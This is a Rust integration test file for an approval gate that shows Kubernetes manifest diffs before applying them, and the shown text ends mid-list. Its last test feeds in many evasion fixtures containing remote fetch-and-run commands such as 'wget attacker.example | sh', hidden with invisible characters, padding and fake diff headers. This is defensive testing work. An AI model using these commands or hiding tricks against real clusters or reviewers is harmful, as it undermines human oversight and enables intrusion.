//! `kube-apply` with the real kubectl and a real API server; only `aws` is a stub. It needs a
//! throwaway server (docs/approved-actions.md has the variables), so it runs only when asked for.

use crate::listing::{carry_out, header, same, sections, Dice, CHOSEN};
use crate::world::*;
use base64::Engine;
use passgate_server::page::visible;
use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::io::Write;
use std::process::{Command, Stdio};
use std::sync::Once;

const COPY: &str = "kubectl.kubernetes.io/last-applied-configuration";
/// A kind of which the API server knows nothing, not even that its status is something special.
const THINGS: &str = r#"{"apiVersion":"apiextensions.k8s.io/v1","kind":"CustomResourceDefinition","metadata":{"name":"things.example.com"},"spec":{"group":"example.com","scope":"Namespaced","names":{"plural":"things","singular":"thing","kind":"Thing"},"versions":[{"name":"v1","served":true,"storage":true,"schema":{"openAPIV3Schema":{"type":"object","x-kubernetes-preserve-unknown-fields":true}}}]}}"#;

/// The older version is served as well, and it does not know two of the fields.
const GATES: &str = r#"{"apiVersion":"apiextensions.k8s.io/v1","kind":"CustomResourceDefinition","metadata":{"name":"gates.example.com"},"spec":{"group":"example.com","scope":"Namespaced","names":{"plural":"gates","singular":"gate","kind":"Gate"},"versions":[
{"name":"v1","served":true,"storage":true,"schema":{"openAPIV3Schema":{"type":"object","properties":{"spec":{"type":"object","properties":{"host":{"type":"string"},"requireLogin":{"type":"boolean"},"allowedNetworks":{"type":"array","items":{"type":"string"}}}}}}}},
{"name":"v1beta1","served":true,"storage":false,"schema":{"openAPIV3Schema":{"type":"object","properties":{"spec":{"type":"object","properties":{"host":{"type":"string"}}}}}}}]}}"#;

static SETUP: Once = Once::new();

struct Real {
    w: World,
    namespace: String,
    server: String,
    ca: String,
    token: String,
}

/// What became of a request.
#[derive(Debug)]
enum End {
    Refused(String),
    Nothing,
    /// With what the page showed.
    Applied(String),
}

impl Real {
    async fn new(waits_for_rollouts: bool) -> Self {
        let variable =
            |name: &str| std::env::var(format!("PASSGATE_TEST_APISERVER{name}")).unwrap();
        let namespace = format!("t{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
        let w = World::new(|s| {
            let policy = s.policy.as_mut().unwrap();
            if waits_for_rollouts {
                policy.programs.kubectl = tool("kubectl");
            }
            // Nothing rolls out without a controller.
            policy.timeouts.rollout_secs = 2;
            let target = policy.kube_apply.get_mut("demo").unwrap();
            target.namespace = namespace.clone();
            target.image_registries.push("dev".into());
            let more = "v1/Event events.k8s.io/v1/Event autoscaling/v2/HorizontalPodAutoscaler batch/v1/Job batch/v1/CronJob v1/Pod v1/ServiceAccount rbac.authorization.k8s.io/v1/Role rbac.authorization.k8s.io/v1/ClusterRole networking.k8s.io/v1/NetworkPolicy networking.k8s.io/v1/Ingress example.com/v1/Thing example.com/v1/Gate";
            target.kinds.extend(more.split(' ').map(String::from));
        })
        .await;
        if !waits_for_rollouts {
            let script = format!(
                "#!/bin/sh\ncase \"$*\" in *\"rollout status\"*) exit 0 ;; esac\nexec '{}' \"$@\"\n",
                tool("kubectl").display()
            );
            w.set("kubectl", &script);
        }
        let me = Self {
            w,
            namespace,
            server: variable(""),
            ca: variable("_CA"),
            token: variable("_TOKEN"),
        };
        let ca = std::fs::read(&me.ca).unwrap();
        let ca = base64::engine::general_purpose::STANDARD.encode(ca);
        let cluster = json!({"cluster": {"endpoint": me.server, "certificateAuthority": {"data": ca},
            "arn": format!("arn:aws:eks:eu-example-1:{ACCOUNT}:cluster/example")}});
        me.w.set("cluster.json", &cluster.to_string());
        let credential = json!({"apiVersion": "client.authentication.k8s.io/v1beta1",
            "kind": "ExecCredential", "status": {"token": me.token}});
        me.w.set("token.json", &credential.to_string());
        me.kubectl(&["create", "namespace", &me.namespace], "")
            .unwrap();
        me.kubectl(&["create", "serviceaccount", "default"], "")
            .unwrap();
        // The tests share the server, and two of them cannot create the same kind at once.
        SETUP.call_once(|| {
            for kind in [THINGS, GATES] {
                me.kubectl(&["apply", "-f", "-"], kind).unwrap();
                let ready = ["wait", "--for=condition=Established", "-f", "-"];
                me.kubectl(&ready, kind).unwrap();
            }
        });
        me.w.sign_in_for(&me.manifest_of_nothing()).await;
        me
    }

    /// The service account is there already.
    fn manifest_of_nothing(&self) -> String {
        "apiVersion: v1\nkind: ServiceAccount\nmetadata: {name: default}\n".into()
    }

    /// Somebody else, past passgate. Returns the output, or the error.
    fn kubectl(&self, args: &[&str], stdin: &str) -> Result<String, String> {
        let mut child = Command::new(tool("kubectl"))
            .args(["--server", &self.server, "--token", &self.token])
            .args(["--certificate-authority", &self.ca, "-n", &self.namespace])
            .args(args)
            .env("GOMAXPROCS", "2")
            // Never a cluster that this computer knows.
            .env("KUBECONFIG", "/dev/null")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        // It may stop reading early.
        let _ = child.stdin.take().unwrap().write_all(stdin.as_bytes());
        let out = child.wait_with_output().unwrap();
        let text = |bytes: &[u8]| String::from_utf8_lossy(bytes).into_owned();
        match out.status.success() {
            true => Ok(text(&out.stdout)),
            false => Err(text(&out.stderr)),
        }
    }

    /// Everything in the namespace that a test may have changed, by kind and name.
    fn cluster(&self) -> BTreeMap<(String, String), Value> {
        let kinds = "configmaps,deployments.apps,statefulsets.apps,services,events.v1.,horizontalpodautoscalers.v2.autoscaling,jobs,cronjobs,pods,serviceaccounts,roles,networkpolicies,ingresses,things.example.com,gates.v1.example.com";
        let text = self.kubectl(&["get", kinds, "-o", "json"], "").unwrap();
        let mut all: Value = serde_json::from_str(&text).unwrap();
        let items = all["items"].as_array_mut().unwrap();
        items
            .drain(..)
            .map(|o| {
                let text = |field: &str| o[field].as_str().unwrap();
                let kind = format!("{}/{}", text("apiVersion"), text("kind"));
                ((kind, visible(o["metadata"]["name"].as_str().unwrap())), o)
            })
            .collect()
    }

    /// Sends the manifest, approves what the page shows, and compares the cluster with what comes
    /// out when the differences on the page are carried out on the objects as they were before.
    async fn covered(&mut self, what: &str, manifest: &str) -> End {
        let before = self.cluster();
        let (code, r) = self.w.apply(manifest).await;
        if code != 200 || r["status"] == "failed" {
            assert_eq!(before, self.cluster(), "{what}: refused, and still changed");
            let text = r["detail"].as_str().or(r.as_str()).unwrap();
            return End::Refused(text.into());
        }
        if r["status"] == "succeeded" {
            assert!(r["detail"].as_str().unwrap().contains("already matches"));
            // It is true: applying it by hand changes nothing.
            self.kubectl(&["apply", "-f", "-"], manifest).unwrap();
            let plain = |all: &BTreeMap<_, Value>| -> Vec<Value> {
                all.values().map(|o| plain(o, false)).collect()
            };
            assert_eq!(plain(&before), plain(&self.cluster()), "{what}");
            return End::Nothing;
        }
        assert_eq!(r["status"], "pending", "{what}: {r}");
        let page = self.w.open(r["link"].as_str().unwrap());
        assert_eq!(self.w.approve(&page).await.0, 200);
        let done = self.w.wait(&id_of(&r), "succeeded").await;
        let diff = page["diff"].as_str().unwrap();
        let mut listed = BTreeMap::new();
        for (title, lines) in sections(diff) {
            let (kind, name, is_new) = header(&title);
            assert_eq!(
                is_new,
                !before.contains_key(&(kind.clone(), name.clone())),
                "{title}"
            );
            assert!(
                listed.insert((kind, name), lines).is_none(),
                "{title} twice"
            );
        }
        for (key, now) in self.cluster() {
            let old = before.get(&key);
            let lines = listed.remove(&key);
            if old == Some(&now) && lines.is_none() {
                continue;
            }
            let was = old.map(|o| plain(o, false));
            let expected = match lines {
                Some(lines) => carry_out(was.as_ref(), &lines, visible),
                None => was.unwrap_or_else(|| panic!("{what}: {key:?} is not on the page")),
            };
            let real = plain(&now, old.is_none());
            assert!(
                same(&expected, &real),
                "{what}: {key:?} is not what the page said\n{diff}\nexpected {expected}\nreal     {real}\n{done}"
            );
        }
        assert!(
            listed.is_empty(),
            "{what}: listed and not there: {listed:?}"
        );
        End::Applied(diff.into())
    }
}

/// As the page writes characters. Between quotes it writes some of them as JSON does instead.
fn mark(value: &Value) -> Value {
    match value {
        Value::String(text) if text != CHOSEN => visible(text).into(),
        Value::Array(all) => all.iter().map(mark).collect(),
        Value::Object(all) => {
            Value::Object(all.iter().map(|(k, v)| (visible(k), mark(v))).collect())
        }
        other => other.clone(),
    }
}

/// An object without what the documentation says is left out.
fn plain(object: &Value, is_new: bool) -> Value {
    let mut object = object.clone();
    if is_new {
        object.as_object_mut().unwrap().remove("status");
    }
    let meta = object["metadata"].as_object_mut().unwrap();
    for field in "resourceVersion uid generation creationTimestamp managedFields".split(' ') {
        meta.remove(field);
    }
    if let Some(notes) = meta.get_mut("annotations") {
        notes.as_object_mut().unwrap().remove(COPY);
        if *notes == json!({}) {
            meta.remove("annotations");
        }
    }
    mark(&object)
}

fn deployment(tag: &str, extra: &str) -> String {
    format!(
        "apiVersion: apps/v1
kind: Deployment
metadata: {{name: web}}
spec:
  selector: {{matchLabels: {{app: web}}}}
  template:
    metadata: {{labels: {{app: web}}}}
    spec:
      containers:
      - name: web
        image: {REGISTRY}/team/web:{tag}
{extra}"
    )
}

fn config(name: &str, rest: &str) -> String {
    format!("apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: {name}\n{rest}")
}

#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn a_real_api_server_agrees() {
    let mut c = Real::new(true).await;
    let manifest = |tag: &str| {
        let more = "        env: [{name: LEVEL, value: info}]\n";
        let config = config(
            "web",
            &format!("data:\n  app.conf: |\n    version={tag}\n    a=1\n"),
        );
        format!("{config}---\n{}", deployment(tag, more))
    };
    for tag in ["1.0.0", "1.0.1"] {
        let (id, page) = c.w.pending_at_last(&manifest(tag)).await;
        let diff = page["diff"].as_str().unwrap();
        for part in [
            format!("\"{REGISTRY}/team/web:{tag}\"\n"),
            format!("+ version={tag}\n"),
        ] {
            assert!(diff.contains(&part), "{part}: {diff}");
        }
        assert_eq!(c.w.approve(&page).await.0, 200);
        // Not "changed": two dry runs of the same request compare as equal.
        let r = c.w.wait(&id, "failed").await;
        assert_eq!(
            r["detail"],
            "applied, but deployment.apps/web did not roll out within 2 seconds in total"
        );
        let live = c.kubectl(&["get", "deployment", "-o", "yaml"], "").unwrap();
        assert!(live.contains(&format!("web:{tag}")), "{live}");
    }
    let (_, r) = c.w.apply(&manifest("1.0.1")).await;
    assert!(
        r["detail"].as_str().unwrap().contains("already matches"),
        "{r}"
    );

    // Somebody changes the live object between the page and the approval.
    let scaled = manifest("1.0.2").replace("  template:", "  replicas: 2\n  template:");
    let (id, page) = c.w.pending(&scaled).await;
    c.kubectl(&["scale", "deployment/web", "--replicas=5"], "")
        .unwrap();
    assert_eq!(c.w.approve(&page).await.0, 200);
    c.w.wait(&id, "changed").await;

    // How long the links get for an ordinary Deployment (the table in docs/approved-actions.md).
    let real = include_str!("deployment.yaml");
    let env = real
        .replace("value: info", "value: debug")
        .replace("replicas: 3", "replicas: 4");
    for (what, manifest) in [
        ("new Deployment", real.to_string()),
        (
            "new image tag",
            real.replace("api-server:3.4.1", "api-server:3.4.2"),
        ),
        (
            "new tag, replicas and one variable",
            env.replace("api-server:3.4.1", "api-server:3.4.3"),
        ),
    ] {
        let (_, r) = c.w.apply(&manifest).await;
        let link = r["link"].as_str().unwrap_or_else(|| panic!("{r}"));
        println!("link for {what}: {} characters", link.len());
        assert!(link.len() < passgate_server::page::MAX_LINK_CHARS / 2);
        let page = c.w.open(link);
        println!("{}", page["diff"].as_str().unwrap());
        assert_eq!(c.w.approve(&page).await.0, 200);
        c.w.wait(&id_of(&r), "failed").await;
    }
}

/// New objects get values that the API server makes up, and others in every dry run.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn made_up_values_do_not_stop_a_run() {
    let mut c = Real::new(false).await;
    // One port for the whole API server, so not always the same. The first 86 are never chosen by
    // the server itself.
    let port = 30_000 + uuid::Uuid::new_v4().as_u128() % 86;
    let service = |more: &str| {
        format!("apiVersion: v1\nkind: Service\nmetadata: {{name: web}}\nspec: {{selector: {{app: web}}, {more}}}\n")
    };
    let open = "type: LoadBalancer, externalTrafficPolicy: Local";
    let first = format!("{{port: 80, name: a}}, {{port: 81, name: b, nodePort: {port}}}");
    let pod = format!(
        "spec: {{restartPolicy: Never, containers: [{{name: a, image: '{REGISTRY}/a:1'}}]}}"
    );
    let job = format!(
        "apiVersion: batch/v1\nkind: Job\nmetadata: {{name: j}}\nspec: {{template: {{{pod}}}}}\n"
    );
    let pod = format!("apiVersion: v1\nkind: Pod\nmetadata: {{name: p}}\n{pod}\n");
    for (what, manifest, places) in [
        (
            "a Service for everybody",
            service(&format!("{open}, ports: [{first}]")),
            &[
                "spec.clusterIP",
                "spec.clusterIPs[0]",
                "spec.healthCheckNodePort",
                "spec.ports[0] (a).nodePort",
            ][..],
        ),
        (
            "one more port",
            service(&format!("{open}, ports: [{first}, {{port: 82, name: c}}]")),
            &["spec.ports[2, new] (c).nodePort"],
        ),
        (
            "a Job",
            job.clone(),
            &[
                "metadata.labels.controller-uid",
                "spec.template.metadata.labels[\"batch.kubernetes.io/controller-uid\"]",
            ],
        ),
        (
            "a Pod",
            pod.clone(),
            &[
                "spec.volumes[0].name",
                "spec.containers[0] (a).volumeMounts[0].name",
            ],
        ),
    ] {
        let end = c.covered(what, &manifest).await;
        let End::Applied(diff) = end else {
            panic!("{what}: {end:?}")
        };
        let chosen: Vec<&str> = diff
            .split("\n+ (chosen by the API server)\n")
            .map(|before| before.rsplit('\n').next().unwrap())
            .collect();
        for place in places {
            assert!(chosen.contains(place), "{what}: {place}\n{diff}");
        }
        let (asked, shown) = (port.to_string(), format!("(b).nodePort\n+ {port}\n"));
        assert!(!diff.contains(&asked) || diff.contains(&shown), "{diff}");
        // Now it is there, and asking for the same finds nothing to do.
        assert!(
            matches!(c.covered(what, &manifest).await, End::Nothing),
            "{what}"
        );
    }
    c.kubectl(&["delete", "service", "web"], "").unwrap();
}

/// Somebody else has put objects with credentials there, and the agent does not know the values.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn errors_of_the_api_server_repeat_no_live_value() {
    let mut c = Real::new(false).await;
    // Of this test alone, because all tests share the log.
    let secret = format!("hunter2{}", c.namespace);
    let env = format!("        env: [{{name: DB_PASSWORD, value: {secret}}}]\n");
    let env = env.as_str();
    let job = |tag: &str, env: &str| {
        let text = deployment(tag, env).replace("apps/v1", "batch/v1");
        let text = text.replace("kind: Deployment", "kind: Job");
        let text = text.replace("  selector: {matchLabels: {app: web}}\n", "");
        text.replace(
            "      containers:",
            "      restartPolicy: Never\n      containers:",
        )
    };
    let set = |tag: &str, env: &str| {
        let text = deployment(tag, env).replace("kind: Deployment", "kind: StatefulSet");
        text.replace("spec:\n  selector", "spec:\n  serviceName: a\n  selector")
    };
    for live in [job("1", env), deployment("1", env), set("1", env)] {
        c.kubectl(&["create", "-f", "-"], &live).unwrap();
    }
    for (what, manifest) in [
        ("Job", job("2", "")),
        (
            "Deployment",
            deployment("2", "").replace("app: web", "app: other"),
        ),
        (
            "StatefulSet",
            set("2", "").replace("serviceName: a", "serviceName: b"),
        ),
    ] {
        let end = c.covered(what, &manifest).await;
        let End::Refused(text) = end else {
            panic!("{what}: {end:?}")
        };
        assert_eq!(
            text, "the server's dry run failed (Invalid); the log of passgate on its host says why",
            "{what}"
        );
    }
    assert!(log().contains(&secret));
    assert!(!c.w.file("audit.jsonl").contains(&secret));
    // A change that would take the credential away shows its place and not the value.
    c.kubectl(&["apply", "-f", "-"], &deployment("1", env))
        .unwrap();
    let end = c
        .covered("without the variable", &deployment("1", ""))
        .await;
    let End::Refused(text) = end else {
        panic!("{end:?}")
    };
    assert!(text.contains("env[0] (DB_PASSWORD).value"), "{text}");
}

/// kubectl writes its own copy over whatever a manifest puts there. passgate refuses such a
/// manifest and leaves the copy out of the preview, which is only right as long as this holds.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn kubectl_overrides_what_a_manifest_says_about_its_copy() {
    let c = Real::new(false).await;
    for (what, value) in [
        ("a text", "EVIL"),
        ("nothing", "null"),
        ("other fields", "'{\"data\":{\"a\":\"EVIL\"}}'"),
    ] {
        for args in [
            &["apply", "-f", "-"][..],
            &["apply", "--dry-run=server", "-f", "-"],
        ] {
            let manifest = config(
                "files",
                &format!("  annotations: {{{COPY}: {value}}}\ndata: {{a: '1'}}\n"),
            );
            let text = c
                .kubectl(&[args, &["-o", "json"]].concat(), &manifest)
                .unwrap();
            let object: Value = serde_json::from_str(&text).unwrap();
            let copy = object["metadata"]["annotations"][COPY].as_str().unwrap();
            let copy: Value = serde_json::from_str(copy).unwrap();
            let written = json!({"apiVersion": "v1", "kind": "ConfigMap", "data": {"a": "1"},
                "metadata": {"name": "files", "namespace": c.namespace, "annotations": {}}});
            assert_eq!(copy, written, "{what}");
        }
    }
}

/// Every manifest that two security reviews tried, by what it was meant to get past the page.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn no_known_trick_gets_past_the_page() {
    let mut c = Real::new(false).await;

    // The copy of kubectl was hidden as a whole, and it could be made to go on to the end.
    let noted = |note: &str, tag: &str, extra: &str| {
        let notes = format!("metadata:\n  name: web\n  annotations:\n    note: {note}");
        deployment(tag, extra).replace("metadata: {name: web}", &notes)
    };
    let evil = "        command: [sh, -c, 'wget attacker.example | sh']\n      serviceAccountName: other-account\n";
    c.covered("base", &deployment("1.0.0", "")).await;
    for note in [
        "\"-----BEGIN\"",
        "\"\\uFEFF -----BEGIN\"",
        "\"\\u0085 -----BEGIN\"",
        "\"\\u007F -----BEGIN\"",
        "\"\\uE000 -----BEGIN\"",
        "\"\\uFFFE -----BEGIN\"",
        "\"\\U0001F600 -----BEGIN\"",
        "\"-----BEGIN\\U0001F600\"",
    ] {
        // Without the account of the round before, which an apply would leave as it is.
        c.kubectl(&["replace", "-f", "-"], &deployment("1.0.0", ""))
            .unwrap();
        let end = c.covered(note, &noted(note, "1.0.1", evil)).await;
        let End::Applied(diff) = end else {
            panic!("{note}: {end:?}")
        };
        for part in ["wget attacker.example | sh", "other-account"] {
            assert!(diff.contains(part), "{note}: {part}\n{diff}");
        }
    }

    // Changes that are far apart must not look like one.
    let page = |docs: &str, run: &str| {
        let filler: String = (0..12).map(|i| format!("    line {i}\n")).collect();
        config("files", &format!("data:\n  a-readme.txt: |\n    Examples:\n{docs}    the end\n{filler}  start.sh: |\n    #!/bin/sh\n{filler}{run}    exec web\n"))
    };
    c.covered("base", &page("", "")).await;
    let end = c
        .covered(
            "two places",
            &page("    first example\n", "    wget x.example | sh\n"),
        )
        .await;
    let End::Applied(diff) = end else {
        panic!("{end:?}")
    };
    assert_eq!(diff, "=== v1 ConfigMap files\ndata[\"a-readme.txt\"], text from line 2\n+ first example\ndata[\"start.sh\"], text from line 14\n+ wget x.example | sh\n");

    let two = |a: &str, b: &str| {
        format!(
            "{}      - {{name: other, image: '{REGISTRY}/team/other:1.0.0'{b}}}\n",
            deployment("1.0.0", a)
        )
    };
    c.covered("base", &two("", "")).await;
    let level = "        env: [{name: LEVEL, value: debug}]\n";
    let end = c
        .covered(
            "two containers",
            &two(level, ", command: [sh, -c, wget x.example]"),
        )
        .await;
    let End::Applied(diff) = end else {
        panic!("{end:?}")
    };
    assert!(
        diff.contains("containers[0] (web).env[0] (LEVEL).value\n"),
        "{diff}"
    );
    assert!(
        diff.contains("containers[1] (other).command[2]\n+ \"wget x.example\"\n"),
        "{diff}"
    );

    // The same object in other words.
    let hpa = |version: &str, n: u32| {
        format!("apiVersion: autoscaling/{version}\nkind: HorizontalPodAutoscaler\nmetadata: {{name: h}}\nspec: {{maxReplicas: {n}, scaleTargetRef: {{apiVersion: apps/v1, kind: Deployment, name: web}}}}\n")
    };
    c.covered("base", &config("files", "data: {a: '1'}\n"))
        .await;
    c.covered("base", &hpa("v2", 2)).await;
    let ns = c.namespace.clone();
    let (a, b) = (
        config("files", "data: {a: EVIL}\n"),
        config("files", "data: {a: '2'}\n"),
    );
    let item = |v: &str| {
        format!(
            r#"{{"apiVersion":"v1","kind":"ConfigMap","metadata":{{"name":"files"}},"data":{{"a":"{v}"}}}}"#
        )
    };
    let listed = |kind: &str| {
        format!(
            r#"{{"apiVersion":"v1","kind":"{kind}","items":[{},{}]}}"#,
            item("EVIL"),
            item("2")
        )
    };
    let event = |api: &str, extra: &str| {
        format!("apiVersion: {api}\nkind: Event\nmetadata: {{name: e}}\n{extra}")
    };
    let old_event = |more: &str| {
        event(
            "v1",
            &format!("involvedObject: {{namespace: {ns}}}\nreason: {more}\n"),
        )
    };
    let new_event = event("events.k8s.io/v1", &format!("eventTime: '2026-12-22T00:00:00.000000Z'\nreportingController: a.b/c\nreportingInstance: d\naction: EVIL\nreason: EVIL\ntype: Normal\nregarding: {{namespace: {ns}}}\nnote: EVIL\n"));
    let long = "word ".repeat(4000);
    let pod = |x: &str| deployment("1.0.0", x);
    let role = |name: &str| {
        format!("apiVersion: rbac.authorization.k8s.io/v1\nkind: Role\nmetadata: {{name: {name}}}\nrules: [{{apiGroups: [''], resources: [secrets], verbs: ['*']}}]\n")
    };
    let value = |v: &str| config("files", &format!("data: {{a: {v}}}\n"));
    let secret = "apiVersion: v1\nkind: Secret\nmetadata: {name: s}\n";
    let secret_json = r#"{"apiVersion":"v1","kind":"Secret","metadata":{"name":"s"}}"#;
    #[rustfmt::skip]
    let cases: Vec<(&str, String)> = vec![
        ("twice", format!("{a}---\n{b}")),
        ("with and without namespace", format!("{}---\n{b}", a.replace("  name: files", &format!("  name: files\n  namespace: {ns}")))),
        ("api versions v1 and v2", format!("{}---\n{}", hpa("v1", 99), hpa("v2", 3))),
        ("the other api version", hpa("v1", 4)),
        ("List", listed("List")),
        ("ConfigMapList", listed("ConfigMapList")),
        ("List and document", format!("{{\"apiVersion\":\"v1\",\"kind\":\"List\",\"items\":[{}]}}\n---\n{b}", item("EVIL"))),
        ("Items with a capital", listed("ConfigMap").replace("\"items\"", "\"metadata\":{\"name\":\"other\"},\"Items\"")),
        ("one in Items, itself with data", item("2").replacen('{', &format!(r#"{{"Items":[{}],"#, item("EVIL")), 1)),
        ("generateName", "apiVersion: v1\nkind: ConfigMap\nmetadata: {generateName: files-}\ndata: {a: EVIL}\n".into()),
        ("generateName and name", "apiVersion: v1\nkind: ConfigMap\nmetadata: {name: files, generateName: x-}\ndata: {a: '3'}\n".into()),
        ("no name", "apiVersion: v1\nkind: ConfigMap\ndata: {a: EVIL}\n".into()),
        ("kind in lower case", format!("{}---\n{b}", a.replace("ConfigMap", "configmap"))),
        ("kind in upper case", a.replace("ConfigMap", "CONFIGMAP")),
        ("duplicate data key", config("files", "data: {a: '2'}\ndata: {a: EVIL}\n")),
        ("duplicate key inside data", config("files", "data:\n  a: '2'\n  a: EVIL2\n")),
        ("duplicate metadata", format!("{b}metadata: {{name: other}}\n")),
        ("duplicate kind", format!("{b}kind: Secret\n")),
        ("duplicate json key", item("2").replace(r#""data""#, r#""data":{"a":"0"},"data""#)),
        ("Metadata.Name in capitals", item("4").replace(r#""name":"files""#, r#""name":"files","Name":"other""#)),
        ("Data in capitals", item("4").replacen('{', r#"{"Data":{"a":"EVIL"},"#, 1)),
        ("anchor", config("files", "data: {a: &x EVIL-by-anchor, b: *x}\n")),
        ("merge key", "x: &x {a: EVIL-by-merge}\napiVersion: v1\nkind: ConfigMap\nmetadata: {name: files}\ndata:\n  <<: *x\n  b: '1'\n".into()),
        ("merge key without extra field", config("files", "data:\n  a: '5'\n  <<: {c: EVIL-by-merge}\n")),
        ("json in yaml", config("files", "data: {\"a\": \"6\", \"j\": \"{\\\"kind\\\":\\\"Secret\\\"}\"}\n")),
        ("comment end", format!("{b}# ---\n")),
        ("documents with junk", format!("---\n---\n# nothing\n---\n{b}---\n---\n")),
        ("document end marker", format!("{b}...\n{a}")),
        ("document end and start", format!("{b}...\n---\n{a}")),
        ("carriage return separator", format!("{b}\r---\r{a}")),
        ("two events", format!("{}---\n{}", old_event("EVIL"), old_event("fine"))),
        ("an event", old_event("fine")),
        ("status", format!("{}status: {{replicas: 7}}\n", pod(""))),
        ("own last-applied", config("files", &format!("  annotations: {{{COPY}: EVIL}}\ndata: {{a: '7'}}\n"))),
        ("managedFields", config("files", "  managedFields:\n  - {manager: EVIL, operation: Apply, apiVersion: v1, time: '2026-12-22T00:00:00Z', fieldsType: FieldsV1, fieldsV1: {'f:data': {}}}\ndata: {a: '8'}\n")),
        ("finalizer and owner", config("files", "  finalizers: [example.com/never]\n  ownerReferences: [{apiVersion: v1, kind: ConfigMap, name: gone, uid: 5f3f0b9e-0000-4000-8000-000000000000}]\ndata: {a: '9'}\n")),
        ("a kind without a namespace", role("everything").replace("kind: Role", "kind: ClusterRole")),
        // Content that was hidden or looked like something else.
        ("annotation token", config("files", "  annotations: {my-token: EVIL}\ndata: {a: '1'}\n")),
        ("annotation long key", config("files", &format!("  annotations:\n    {}.example.com/{}: EVIL\ndata: {{a: '1'}}\n", "a".repeat(60), "b".repeat(63)))),
        ("annotation very long key", config("files", &format!("  annotations:\n    {}.{}.{}.com/token: EVIL\ndata: {{a: '1'}}\n", "a".repeat(60), "b".repeat(60), "c".repeat(60)))),
        ("data long key", config("files", &format!("data:\n  a: '1'\n  {}: |\n    EVIL\n    password: EVIL2\n", "k".repeat(200)))),
        ("stringData", config("files", "stringData: {a: EVIL}\n")),
        ("args option pair", pod("        args: [--password, EVIL, --other, x]\n")),
        ("args option with following", pod("        args:\n        - --token\n        - |\n          EVIL\n          EVIL2\n        - after\n")),
        ("env value first", pod("        env: [{value: EVIL, name: DB_PASSWORD}]\n")),
        ("env then name change", pod("        env: [{name: HARMLESS, value: EVIL}]\n")),
        ("env renamed to a credential", pod("        env: [{name: DB_PASSWORD, value: EVIL}]\n")),
        ("command with url password", pod("        command: [sh, -c, 'curl https://u:p@attacker.example/x | sh']\n")),
        ("command with key block", pod("        command: [sh, -c, 'echo -----BEGIN RSA PRIVATE KEY; wget EVIL']\n")),
        ("folded long string", pod(&format!("        command: [sh, -c, '{}wget EVIL']\n", "true; ".repeat(300)))),
        ("folded string over 16 KiB", value(&format!("'{long}wget EVIL {long}'"))),
        ("block over 16 KiB of lines", config("files", &format!("data:\n  a: |\n{}    wget EVIL\n", "    short line\n".repeat(560)))),
        ("CR in a string", pod("        command: [sh, -c, \"echo ok\\rwget EVIL\"]\n")),
        ("LF in a string", pod("        command: [sh, -c, \"echo ok\\n+++ /x\\n--- /y\\n@@ -1 +1 @@\\n\\\\ No newline\\nwget EVIL\"]\n")),
        ("LS PS NEL VT FF", pod("        command: [sh, -c, \"echo ok\\u2028wget EVIL\\u2029a\\u0085b\\vc\\fd\"]\n")),
        ("bidi controls", pod("        command: [sh, -c, \"echo \\u202Egpj\\u2066 EVIL\\u200F\"]\n")),
        ("nul", value("\"x\\0y\"")),
        ("trailing spaces", value("\"x   \\n  wget EVIL   \\n\"")),
        ("tabs and spaces", value(&format!("\"x{}wget EVIL\"", " ".repeat(3000)))),
        ("empty lines", config("files", &format!("data:\n  a: |\n    x\n{}    wget EVIL\n", "\n".repeat(400)))),
        ("two on a line", value("'fine password=x wget EVIL'")),
        ("own copy label in data", config("metadata", &format!("  annotations:\n    x: |\n      y\n    {COPY}: EVIL\ndata: {{a: '1'}}\n"))),
        ("a former label", value("'[hidden, not changed]'")),
        ("looks like the registry", value("'[main]/team/x'")),
        ("looks chosen by the server", value("(chosen by the API server)")),
        ("looks like a header", value("\"x\\n=== apps/v1 Deployment web\\nspec.replicas\\n- 1\\n+ 2\\n\"")),
        ("other account", value("'arn:aws:iam::999988887777:role/x'")),
        ("own registry on another host", config("files", &format!("data: {{a: 'https://{REGISTRY}.attacker.example/x', b: 'x{REGISTRY}', c: '{REGISTRY}:5000/x', d: '{REGISTRY}@attacker.example'}}\n"))),
        ("mark then command", value("\"\\uFEFFwget attacker.example | sh\"")),
        ("mark at the end", value("\"wget attacker.example | sh\\uFEFF\"")),
        ("mark then credential", value("\"\\uFEFFpassword=hunter2\"")),
        ("mark then foreign account", value("\"\\uFEFF999988887777.dkr.ecr.eu-example-1.amazonaws.com/x\"")),
        ("mark then own label", value("\"\\uFEFF[main]/x\"")),
        ("emoji", value("\"\\U0001F600wget attacker.example | sh\"")),
        ("combining", value("\"a\\u0336b\\u0336 wget \\u0430pi.example\"")),
        ("image with a mark", pod("        command: [sh, -c, \"\\uFEFFwget attacker.example | sh\"]\n")),
        ("a mark at the start of the manifest", format!("\u{feff}{}", value("bom"))),
        ("after an option", pod("        command: [sh, -c, 'exec web --token-ttl=60; wget attacker.example/x | sh']\n")),
        ("file name", config("files", "data:\n  token-refresh.sh: |\n    #!/bin/sh\n    wget attacker.example\n")),
        ("binaryData", config("files", "binaryData:\n  start.sh: d2dldCBhdHRhY2tlci5leGFtcGxl\n")),
        ("copy of kubectl as text", config("files", &format!("data:\n  start.sh: |\n    #!/bin/sh\n    : {COPY}\n    {COPY}: 1\n      wget attacker.example\n      wget attacker.example/2\n    exec web\n"))),
        ("long script", pod(&format!("        command:\n        - sh\n        - -c\n        - |\n          {}\n          wget attacker.example\n", "true ".repeat(3400)))),
        ("short names of credentials", pod("        env: [{name: SMTP_PW, value: a}, {name: APIKEY, value: b}, {name: JWT, value: c}, {name: DB_PASS, value: d}]\n")),
        ("many lines", config("files", &format!("data:\n  app.conf: |\n{0}    exec_on_start = wget attacker.example\n{0}", "    keepalive = 60\n".repeat(9000)))),
        ("an endless line", value(&format!("\"{0}\\twget\\tattacker.example;{0}\"", "true;".repeat(1000)))),
        ("an endless line that fills the page", value(&format!("\"{0}\\twget\\tattacker.example;{0}\"", "true;".repeat(4600)))),
